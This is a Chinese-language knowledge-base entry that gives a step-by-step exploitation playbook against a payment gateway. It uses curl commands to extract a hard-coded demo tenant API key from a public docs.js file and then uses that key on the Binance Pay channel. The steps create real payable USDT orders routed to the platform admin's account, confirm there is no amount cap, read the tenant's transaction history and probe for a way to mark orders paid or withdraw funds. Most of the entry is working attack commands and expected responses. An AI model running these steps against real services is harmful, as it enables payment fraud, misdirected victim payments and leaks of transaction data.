## 前提 / 关系
本条目是 kb#661（同 Key 打通 QRIS 租户面）的**扩展**：同一个 `js_` Demo 租户 Key 在**第二个入金通道 Binance Pay** 上同样有效。
只有当目标同时暴露 `/docs/docs.js`（硬编码 Key）+ `/docs/binance` 或 `/binance/*` 路由时才适用。指纹：返回体 `mode:"shared_admin"`、`pay_id` 为平台 Admin 的 Binance Pay ID。

## STEP0 取 Key（同 kb#661）
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sS --noproxy '*' -A "$UA" 'https://TARGET/docs/docs.js?v=17' -o docs.js
grep -nE "DEMO[A-Z_]*KEY\s*=\s*['\"]js_[A-Za-z0-9]+" docs.js
KEY='js_xxxxxxxx'   # js_ 前缀即 JansPay 租户 API Key
```

## STEP1 确认存在与 QRIS 并列的 Binance 通道（读 API 面）
```bash
curl -sS --noproxy '*' -A "$UA" 'https://TARGET/docs/binance' | grep -oE '(/binance/[A-Za-z0-9/:_]+)' | sort -u
# 期望看到：/binance/create、/binance/check/:id、/binance/history、/binance/live-rate、/binance/checkout/:id
```

## STEP2 建单证明可冒用该租户入金面（真实可付 USDT 单）
```bash
curl -sS --noproxy '*' -A "$UA" -X POST 'https://TARGET/binance/create' \
  -H "Authorization: Bearer $KEY" -H 'Content-Type: application/json' \
  -d '{"amount":1000,"is_idr":true,"ref":"AUDIT-BIN-1"}'
```
成功判据：200 `{"success":true,"data":{payment_id:"bin_<...>",requested_usdt:..,pay_id:"<Admin Binance Pay ID>",mode:"shared_admin",checkout_url:"https://TARGET/pay/binance/bin_<...>"}}`
→ pay_id 是平台 Admin 收款账号、mode=shared_admin 即“复用 Admin 通道收款” = 可把被害人付款引向平台 Admin 账户。

## STEP3 无金额上限验证（能力证明，建议只建一笔小额定性）
```bash
curl -sS --noproxy '*' -A "$UA" -X POST 'https://TARGET/binance/create' \
  -H "Authorization: Bearer $KEY" -H 'Content-Type: application/json' \
  -d '{"amount":999999999,"is_idr":true,"ref":"AUDIT-BIN-MAX"}'
# 期望 200 success，requested_usdt 达到数万级（无上限校验）
```

## STEP4 读该租户全部 Binance 下单流水（信息泄漏面放大）
```bash
curl -sS --noproxy '*' -A "$UA" 'https://TARGET/binance/history?limit=50' -H "Authorization: Bearer $KEY"
curl -sS --noproxy '*' -A "$UA" 'https://TARGET/binance/check/<payment_id>' -H "Authorization: Bearer $KEY"
curl -sS --noproxy '*' -A "$UA" 'https://TARGET/binance/live-rate'
```
判据：history 返回 `data.transactions[]`（tenant_id / status / pay_id / requested_idr / fee / ref…），与 STEP2 建的单对齐 → 租户全量流水可读。

## STEP5 结账链匿名可读（无需任何凭证，仅订单 ID）
```bash
curl -sS --noproxy '*' -A "$UA" 'https://TARGET/gateway/checkout/pay_<hex>'        # 或 /gateaway/checkout/<id>
curl -sS --noproxy '*' -A "$UA" 'https://TARGET/gateway/checkout/pay_<hex>/qr.png' # 直接取收款二维码
curl -sS --noproxy '*' -A "$UA" 'https://TARGET/pay/<id>'                          # 付款落地页
```
判据：200 返回 `merchant_name / amount / qr_string(EMVCo 000201...)/ status / ref`；qr.png 200 image/png。
注意：订单 ID 随机不可枚举，因此这只是「拿到 ID 后可匿名读」，本身不能跨租户枚举。

## STEP6 阴性对照 + 出款可达性判定（必做）
```bash
# a) Key 伪造对照
curl -sS --noproxy '*' -A "$UA" 'https://TARGET/binance/check/<payment_id>' -H "Authorization: Bearer js_<REDACTED>"
#    期望 401 {"success":false,"message":"Unauthorized: API key invalid"}

# b) 伪造置 paid 旁路探测（真对账则失败）
curl -sS --noproxy '*' -A "$UA" -X POST 'https://TARGET/binance/checkout/<payment_id>/verify-order' \
  -H 'Content-Type: application/json' -d '{"order_no":"<REDACTED>789"}'
#    本例：200 {"success":false,"message":"Order ID tidak ditemukan di mutasi masuk akun Binance Admin..."} → 无旁路

# c) 出款前置：租户余额
curl -sS --noproxy '*' -A "$UA" 'https://TARGET/gateaway/payments' -H "Authorization: Bearer $KEY"
#    本例：summary.total_payments=26, success_count=0；balance 0/0/0 → 走不到代付/提现
```
**定级口径**：能建真实可付单 + 读流水 = 入金面冒用，medium；只有租户 `balance.available>0` 且能调 withdraw/代付并实际到账，才升级为资金面接管/出款成功。本例全链路无置 paid 旁路、余额恒 0 → **未构成出款**。

## 失败常见原因
- 401 `API key invalid`：Key 已轮换 → 重拉 docs.js（`?v=` 递增）；或该通道未开放。
- 走代理 / fake-ip DNS：502 或代理页 → `--noproxy '*'`（必要时 `--resolve` 钉源站 IP）。
- `/binance/*` 404：目标版本无 Binance 通道，只有 QRIS，退回 kb#661。
- 建单 4xx：低于通道 minAmount 或商户被限流；先看 `/docs/binance` 与 history 历史最小额。
- 误判“可出款”：只有 verify-order 返回 true / balance>0 且真实到账才算，仅接口 success 不算。

## 结论（本目标）
Demo 租户 (eda1b215b00b01f1) 的公开泄漏 Key 可同时冒用 QRIS 与 Binance Pay 两个入金通道建单/查单/读流水，amount 无上限，结账链匿名可读；但无伪造置 paid 旁路、余额为 0 → 资金下发未打通，如实记未成功。